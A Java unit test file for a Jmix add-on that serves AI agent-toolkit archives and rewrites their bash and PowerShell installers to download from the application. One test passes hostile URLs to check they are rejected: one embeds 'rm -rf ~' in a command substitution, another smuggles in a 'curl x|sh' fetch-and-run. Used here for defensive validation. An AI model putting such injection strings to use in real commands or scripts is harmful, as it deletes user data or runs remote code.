package io.jmix.aiskillsi.toolkit;

import io.jmix.aiskillsi.AiskillsiProperties;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.concurrent.TimeUnit;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.assertj.core.api.Assumptions.assumeThat;

class AgentToolkitTest {

    private static final String URL = "https://jmix.corp.local/aiskillsi/toolkit";

    private static AgentToolkit toolkit(boolean localMcpOnly, String dir) {
        return new AgentToolkit(new AiskillsiProperties(AiskillsiProperties.Source.APP, "", dir, localMcpOnly, "",
                "https://raw.githubusercontent.com/jmix-framework/jmix-agent-toolkit/",
                "https://github.com/jmix-framework/jmix-agent-toolkit/tree/", List.of("v3", "v2")));
    }

    @Test
    void servesTheBundledVersions() {
        AgentToolkit toolkit = toolkit(false, "");

        assertThat(toolkit.getVersions()).extracting(AgentToolkit.Version::name).containsExactly("v3", "v2");
        byte[] tarGz = toolkit.archive("v3", "jmix-agent-toolkit-v3.tar.gz").orElseThrow();
        assertThat(tarGz[0]).isEqualTo((byte) 0x1f);   // gzip magic
        assertThat(tarGz[1]).isEqualTo((byte) 0x8b);
        byte[] zip = toolkit.archive("v2", "jmix-agent-toolkit-v2.zip").orElseThrow();
        assertThat(new String(zip, 0, 2, StandardCharsets.US_ASCII)).isEqualTo("PK");
        assertThat(toolkit.archive("v3", "jmix-agent-toolkit-v2.zip")).isEmpty();
        assertThat(toolkit.archive("v9", "jmix-agent-toolkit-v9.zip")).isEmpty();
    }

    @Test
    void pointsTheBashInstallerAtTheApplication() throws Exception {
        String sh = toolkit(false, "").installer("v3", "install.sh", URL).orElseThrow();

        assertThat(sh).contains("\"" + URL + "/${CONTENT_REF}/${REPO_NAME}-${CONTENT_REF}.tar.gz\"")
                .doesNotContain("codeload.github.com")
                .contains("MCP_SERVERS_ALL=\"jetbrains context7 jmix-docs playwright\"");
        assertBashSyntax(sh);
    }

    @Test
    void pointsThePowerShellInstallerAtTheApplication() {
        String ps1 = toolkit(false, "").installer("v2", "install.ps1", URL).orElseThrow();

        assertThat(ps1).contains("\"" + URL + "/$ContentRef/$($script:RepoName)-$ContentRef.zip\"")
                .doesNotContain("codeload.github.com");
    }

    @Test
    void offersOnlyLocalMcpServersWhenAsked() throws Exception {
        AgentToolkit toolkit = toolkit(true, "");

        String sh = toolkit.installer("v3", "install.sh", URL).orElseThrow();
        assertThat(sh).contains("MCP_SERVERS_ALL=\"jetbrains playwright\"  # jmix.aiskillsi.local-mcp-only");
        assertBashSyntax(sh);
        assertThat(toolkit.installer("v3", "install.ps1", URL).orElseThrow())
                .contains("$script:AllMcpServers = @('jetbrains', 'playwright')  # jmix.aiskillsi.local-mcp-only");
    }

    @Test
    void refusesAnAddressThatIsNotAPlainUrl() {
        AgentToolkit toolkit = toolkit(false, "");

        assertThatThrownBy(() -> toolkit.installer("v3", "install.sh", "http://x/$(rm -rf ~)"))
                .isInstanceOf(IllegalArgumentException.class);
        assertThat(AgentToolkit.isSafeUrl("http://evil\";curl x|sh;\"")).isFalse();
        assertThat(AgentToolkit.isSafeUrl("http://[::1]:8080/app")).isTrue();
        assertThat(toolkit.installer("v3", "README.md", URL)).isEmpty();
    }

    @Test
    void aDirectoryReplacesBundledVersionsAndSkipsBrokenOnes(@TempDir Path dir) throws IOException {
        AgentToolkit bundled = toolkit(false, "");
        writeVersion(dir, "v3", bundled);
        Files.writeString(dir.resolve("toolkit.properties"), "v3.commit=0123456789abcdef\nv3.skills=7\n");
        // v4's installer downloads from somewhere the add-on does not know how to rewrite: not served
        writeVersion(dir, "v4", bundled);
        Files.writeString(dir.resolve("v4/install.sh"), "#!/bin/sh\ncurl https://example.com/other.tar.gz\n");

        AgentToolkit toolkit = toolkit(false, dir.toString());

        assertThat(toolkit.getVersions()).extracting(AgentToolkit.Version::name).containsExactly("v3", "v2");
        assertThat(toolkit.getVersion("v3")).hasValueSatisfying(v -> {
            assertThat(v.commit()).isEqualTo("0123456789abcdef");
            assertThat(v.skills()).isEqualTo(7);
            assertThat(v.origin()).isEqualTo(dir.toString());
        });
        assertThat(toolkit.getVersion("v2").orElseThrow().origin()).isEqualTo("bundled");
    }

    @Test
    void servesNothingInGitHubMode() {
        AgentToolkit toolkit = new AgentToolkit(new AiskillsiProperties(AiskillsiProperties.Source.GITHUB, "", "", false, "",
                "https://raw.githubusercontent.com/jmix-framework/jmix-agent-toolkit/",
                "https://github.com/jmix-framework/jmix-agent-toolkit/tree/", List.of("v3")));

        assertThat(toolkit.getVersions()).isEmpty();
    }

    /** Copies the bundled v3 files into {@code <dir>/<name>/} under the names of version {@code name}. */
    private static void writeVersion(Path dir, String name, AgentToolkit bundled) throws IOException {
        Path sub = Files.createDirectories(dir.resolve(name));
        Files.write(sub.resolve("jmix-agent-toolkit-" + name + ".tar.gz"),
                bundled.archive("v3", "jmix-agent-toolkit-v3.tar.gz").orElseThrow());
        Files.write(sub.resolve("jmix-agent-toolkit-" + name + ".zip"),
                bundled.archive("v3", "jmix-agent-toolkit-v3.zip").orElseThrow());
        String original = bundled.installer("v3", "install.sh", URL).orElseThrow()
                .replace("\"" + URL + "/${CONTENT_REF}/${REPO_NAME}-${CONTENT_REF}.tar.gz\"", AgentToolkit.SH_ARCHIVE);
        Files.writeString(sub.resolve("install.sh"), original);
        String ps1 = bundled.installer("v3", "install.ps1", URL).orElseThrow()
                .replace("\"" + URL + "/$ContentRef/$($script:RepoName)-$ContentRef.zip\"", AgentToolkit.PS_ARCHIVE);
        Files.writeString(sub.resolve("install.ps1"), ps1);
    }

    private static void assertBashSyntax(String script) throws Exception {
        Path bash = Path.of("/bin/bash");
        assumeThat(Files.isExecutable(bash)).as("bash available").isTrue();
        Path file = Files.createTempFile("install", ".sh");
        try {
            Files.writeString(file, script);
            Process process = new ProcessBuilder(bash.toString(), "-n", file.toString()).redirectErrorStream(true).start();
            assertThat(process.waitFor(30, TimeUnit.SECONDS)).isTrue();
            assertThat(process.exitValue()).as(new String(process.getInputStream().readAllBytes())).isZero();
        } finally {
            Files.deleteIfExists(file);
        }
    }
}
